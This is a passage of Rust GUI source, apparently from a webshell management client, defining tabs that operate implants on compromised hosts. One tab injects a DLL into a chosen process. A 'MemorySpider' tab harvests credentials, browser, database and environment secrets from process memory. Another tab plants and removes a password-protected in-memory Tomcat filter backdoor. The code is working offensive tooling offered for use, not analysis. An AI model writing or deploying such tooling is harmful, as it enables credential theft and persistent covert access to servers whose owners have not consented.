                        shell_id,
                        st.arch.clone(),
                        build_module_params(
                            &st.method,
                            json!({
                                "dllBytes": b64,
                                "pid": st.pid,
                                "export": st.export_fn.trim(),
                                "args": st.args_str.trim(),
                            }),
                        ),
                    ));
                }
                Err(e) => st.error = Some(format!("读取 DLL 文件失败: {e}")),
            },
            None => st.error = Some("请选择本地 DLL 文件".to_string()),
        }
    }
}

// ---------------------------------------------------------------------------
// 3. MemorySpiderTab
// ---------------------------------------------------------------------------

struct MemorySpiderState {
    scope: String,
    method: String,
    pid: String,
    pattern: String,
    extra_json: String,
    output: String,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MemorySpiderState {
    fn default() -> Self {
        Self {
            scope: "all".to_string(),
            method: "scan".to_string(),
            pid: String::new(),
            pattern: String::new(),
            extra_json: "{}".to_string(),
            output: String::new(),
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_memory_spider(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemorySpider);

    let mut do_run = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("内存抓取调用失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let loading_now = state
        .workbench_store
        .get_or_default::<MemorySpiderState>(shell_id)
        .pending
        .is_some();
    if !loading_now && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter)) {
        do_run = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            ui.label(
                RichText::new("范围:")
                    .size(metrics::FONT_SM)
                    .color(palette.text_muted),
            );
            for s in [
                "all",
                "credentials",
                "database",
                "browser",
                "env",
                "custom",
                "heap",
            ] {
                if ghost_button(ui, &palette, s, st.scope == s).clicked() {
                    st.scope = s.to_string();
                }
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| {
                        primary_button(ui, &palette, "开始抓取")
                            .on_hover_text("开始扫描 (Ctrl+Enter)")
                    })
                    .inner
                    .clicked()
                {
                    do_run = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前扫描请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let split_spec = SplitPaneSpec::new(Id::new(("ms_split", shell_id)), 0.36, 250.0, 260.0);
    split_two_panes_resizable(
        ui,
        &palette,
        split_spec,
        state,
        |ui, state, avail_h| {
            render_left_config_pane(ui, &palette, ("ms_cfg_scroll", shell_id), avail_h, |ui| {
                let pane_top = ui.cursor().top();
                let st = state
                    .workbench_store
                    .get_or_default::<MemorySpiderState>(shell_id);
                let input_w = (ui.available_width() - 88.0).clamp(110.0, 300.0);
                egui::Grid::new(("ms_grid", shell_id))
                    .num_columns(2)
                    .striped(false)
                    .min_col_width(72.0)
                    .spacing([8.0, 6.0])
                    .show(ui, |ui| {
                        ui.label(
                            RichText::new("抓取范围:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        egui::ComboBox::from_id_salt(("ms_scope", shell_id))
                            .selected_text(&st.scope)
                            .width(input_w)
                            .show_ui(ui, |ui| {
                                for s in [
                                    "all",
                                    "credentials",
                                    "database",
                                    "browser",
                                    "env",
                                    "custom",
                                    "heap",
                                ] {
                                    ui.selectable_value(&mut st.scope, s.to_string(), s);
                                }
                            });
                        ui.end_row();

                        ui.label(
                            RichText::new("调用方法:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.method)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center),
                        );
                        ui.end_row();

                        ui.label(
                            RichText::new("目标 PID:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.pid)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center)
                                .hint_text("全部"),
                        );
                        ui.end_row();

                        ui.label(
                            RichText::new("匹配正则:")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.add(
                            egui::TextEdit::singleline(&mut st.pattern)
                                .font(egui::TextStyle::Monospace)
                                .desired_width(input_w)
                                .vertical_align(Align::Center)
                                .hint_text("password|secret|jdbc:..."),
                        );
                        ui.end_row();
                    });

                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new("附加参数 JSON:")
                            .size(metrics::FONT_SM)
                            .color(palette.text_muted),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if ghost_button(ui, &palette, "JSON 格式化", false).clicked() {
                            format_json_in_place(&mut st.extra_json, &mut st.error);
                        }
                    });
                });
                let editor_h = left_pane_editor_height(ui, pane_top, avail_h);
                let json_id = format!("ms_extra_{shell_id}");
                numbered_workbench_code_area_with_lang(
                    ui,
                    &palette,
                    &json_id,
                    &mut st.extra_json,
                    CodeLang::Json,
                    true,
                    editor_h,
                );
            });
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid, elapsed_ms, meta) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MemorySpiderState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                )
            };
            let id_salt = format!("ms_out_{shell_id}");
            render_right_output_pane(
                ui,
                &palette,
                state,
                &id_salt,
                "内存抓取结果",
                loading,
                tid.as_deref(),
                elapsed_ms,
                meta.as_deref(),
                avail_h,
                &mut out,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MemorySpiderState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if do_run {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        match parse_json_object(&st.extra_json) {
            Ok(Value::Object(mut args_map)) => {
                args_map.insert("scope".into(), Value::String(st.scope.clone()));
                if !st.pid.trim().is_empty() {
                    args_map.insert("pid".into(), Value::String(st.pid.trim().to_string()));
                }
                if !st.pattern.trim().is_empty() {
                    args_map.insert(
                        "pattern".into(),
                        Value::String(st.pattern.trim().to_string()),
                    );
                }
                st.error = None;
                st.last_meta = Some(format!("{} · {}", st.method.trim(), st.scope));
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "memoryspider",
                    build_module_params(&st.method, Value::Object(args_map)),
                ));
            }
            Err(e) => st.error = Some(e),
            _ => {}
        }
    }
}

// ---------------------------------------------------------------------------
// 4. MemshellInjectorTab
// ---------------------------------------------------------------------------

struct MemshellInjectorState {
    url_pattern: String,
    filter_name: String,
    password: String,
    secret_key: String,
    header_name: String,
    confirming_remove: bool,
    output: String,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MemshellInjectorState {
    fn default() -> Self {
        Self {
            url_pattern: "/wsnext-ms".to_string(),
            filter_name: "wsnext_ms".to_string(),
            password: "pass".to_string(),
            secret_key: String::new(),
            header_name: "X-Wsnext-Bind".to_string(),
            confirming_remove: false,
            output: String::new(),
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_memshell_injector(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemshellInjector);

    let mut do_inject = false;
    let mut do_remove = false;
    let mut do_list = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                }
                Err(e) => {
                    let msg = format!("内存马操作失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, confirming_now) = {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        (st.pending.is_some(), st.confirming_remove)
    };
    if confirming_now && ui.input_mut(|i| i.consume_key(Modifiers::NONE, Key::Escape)) {
        state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id)
            .confirming_remove = false;
    } else if !loading_now
        && !confirming_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        do_inject = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            if ui
                .add_enabled_ui(!loading, |ui| secondary_button(ui, &palette, "列出"))
                .inner
                .clicked()
            {
                st.confirming_remove = false;
                do_list = true;
            }
            if ui
                .add_enabled_ui(!loading, |ui| danger_button(ui, &palette, "卸载"))
                .inner
                .clicked()
            {
                st.confirming_remove = true;
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| {
                        primary_button(ui, &palette, "注入内存马")
                            .on_hover_text("执行部署操作 (Ctrl+Enter)")
                    })
                    .inner
                    .clicked()
                {
                    st.confirming_remove = false;
                    do_inject = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前请求");
    }

    // Inline uninstall confirmation bar (TOOLBAR_H=30, danger_soft fill, L3 danger_primary_button).
    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.confirming_remove && st.pending.is_none() {
            let target_name = if st.filter_name.trim().is_empty() {
                "默认 Filter"
            } else {
                st.filter_name.trim()
            }
            .to_string();
            let bar_resp = Frame::NONE
                .fill(palette.danger_soft)
                .inner_margin(Margin::symmetric(8, 3))
                .show(ui, |ui| {
                    let avail_w = ui.available_width();
                    if avail_w.is_finite() && avail_w > 0.0 {
                        ui.set_min_width(avail_w);
                    }
                    ui.set_min_height((metrics::TOOLBAR_H - 6.0).max(metrics::CONTROL_H));
                    ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                    ui.horizontal(|ui| {
                        paint_icon(ui, IconKind::Alert, 13.0, palette.danger);
                        ui.label(
                            RichText::new(format!(
                                "确认卸载 Filter「{target_name}」？按 Esc 可取消。"
                            ))
                            .font(semibold_font_for(ui, metrics::FONT_SM))
                            .color(palette.danger),
                        );
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            if danger_primary_button(ui, &palette, "确认卸载").clicked() {
                                st.confirming_remove = false;
                                do_remove = true;
                            }
                            if secondary_button(ui, &palette, "取消").clicked() {
                                st.confirming_remove = false;
                            }
                        });
                    });
                });
            let r = bar_resp.response.rect;
            ui.painter().line_segment(
                [
                    egui::pos2(r.left(), r.bottom()),
                    egui::pos2(r.right(), r.bottom()),
                ],
                Stroke::new(metrics::STROKE_UI, palette.danger.linear_multiply(0.5)),
            );
        }
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let split_spec = SplitPaneSpec::new(Id::new(("memshell_split", shell_id)), 0.36, 250.0, 260.0);
    split_two_panes_resizable(
        ui,
        &palette,
        split_spec,
        state,
        |ui, state, avail_h| {
            render_left_config_pane(
                ui,
                &palette,
                ("memshell_cfg_scroll", shell_id),
                avail_h,
                |ui| {
                    let st = state
                        .workbench_store
                        .get_or_default::<MemshellInjectorState>(shell_id);
                    let input_w = (ui.available_width() - 96.0).clamp(110.0, 300.0);
                    egui::Grid::new(("memshell_grid", shell_id))
                        .num_columns(2)
                        .striped(false)
                        .min_col_width(78.0)
                        .spacing([8.0, 6.0])
                        .show(ui, |ui| {
                            ui.label(
                                RichText::new("路由路径:")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                            ui.add(
                                egui::TextEdit::singleline(&mut st.url_pattern)
                                    .font(egui::TextStyle::Monospace)
                                    .desired_width(input_w)
                                    .vertical_align(Align::Center)
                                    .hint_text("/wsnext-ms"),
                            );
                            ui.end_row();
                            ui.label(
                                RichText::new("Filter 名称:")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                            ui.add(
                                egui::TextEdit::singleline(&mut st.filter_name)
                                    .font(egui::TextStyle::Monospace)
                                    .desired_width(input_w)
                                    .vertical_align(Align::Center)
                                    .hint_text("wsnext_ms"),
                            );
                            ui.end_row();
                            ui.label(
                                RichText::new("连接密码:")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                            ui.add(
                                egui::TextEdit::singleline(&mut st.password)
                                    .desired_width(input_w)
                                    .vertical_align(Align::Center)
                                    .hint_text("留空则不做请求头校验"),
                            );
                            ui.end_row();
                            ui.label(
                                RichText::new("通信密钥:")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                            ui.add(
                                egui::TextEdit::singleline(&mut st.secret_key)
                                    .desired_width(input_w)
                                    .vertical_align(Align::Center)
                                    .hint_text("留空则请求体不加密"),
                            );
                            ui.end_row();
                            ui.label(
                                RichText::new("请求头:")
                                    .size(metrics::FONT_SM)
                                    .color(palette.text_muted),
                            );
                            ui.add(
                                egui::TextEdit::singleline(&mut st.header_name)
                                    .font(egui::TextStyle::Monospace)
                                    .desired_width(input_w)
                                    .vertical_align(Align::Center)
                                    .hint_text("X-Wsnext-Bind"),
                            );
                            ui.end_row();
                        });
                    hline(ui, &palette);
                    egui::CollapsingHeader::new(
                        RichText::new("参数参考")
                            .font(semibold_font_for(ui, metrics::FONT_SM))
                            .color(palette.text_primary),
                    )
                    .id_salt(("memshell_param_ref", shell_id))
                    .default_open(false)
                    .show(ui, |ui| {
                        ui.label(
                            RichText::new("适用容器: Tomcat Servlet 容器动态 Filter 注册")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.label(
                            RichText::new("认证方式: 请求头 <请求头名称>: <连接密码>（留空跳过）")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                        ui.label(
                            RichText::new("数据格式: JSON 请求体（填写通信密钥时启用对称编码）")
                                .size(metrics::FONT_SM)
                                .color(palette.text_muted),
                        );
                    });
                },
            );
        },
        |ui, state, avail_h| {
            let (mut out, mut err, loading, tid, elapsed_ms, meta) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MemshellInjectorState>(shell_id);
                (
                    std::mem::take(&mut st.output),
                    st.error.take(),
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                )
            };
            let id_salt = format!("ms_inj_out_{shell_id}");
            render_right_output_pane(
                ui,
                &palette,
                state,
                &id_salt,
                "内存马操作结果",
                loading,
                tid.as_deref(),
                elapsed_ms,
                meta.as_deref(),
                avail_h,
                &mut out,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MemshellInjectorState>(shell_id);
            st.output = out;
            st.error = err;
        },
    );

    if do_list || do_inject || do_remove {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.pending.is_none() {
            let (method, mut args) = if do_list {
                ("list", json!({}))
            } else if do_remove {
                ("remove", json!({}))
            } else {
                ("inject", json!({}))
            };
            if do_inject {
                args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                args["password"] = Value::String(st.password.trim().to_string());
                if !st.secret_key.trim().is_empty() {
                    args["secretKey"] = Value::String(st.secret_key.trim().to_string());
                }
                args["headerName"] = Value::String(st.header_name.trim().to_string());
            }
            if (do_inject || do_remove) && !st.filter_name.trim().is_empty() {
                args["filterName"] = Value::String(st.filter_name.trim().to_string());
            }
            st.error = None;
            st.last_meta = Some(format!("memshell.{method}"));
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "memshell",
                build_module_params(method, args),
            ));
        }
    }
}
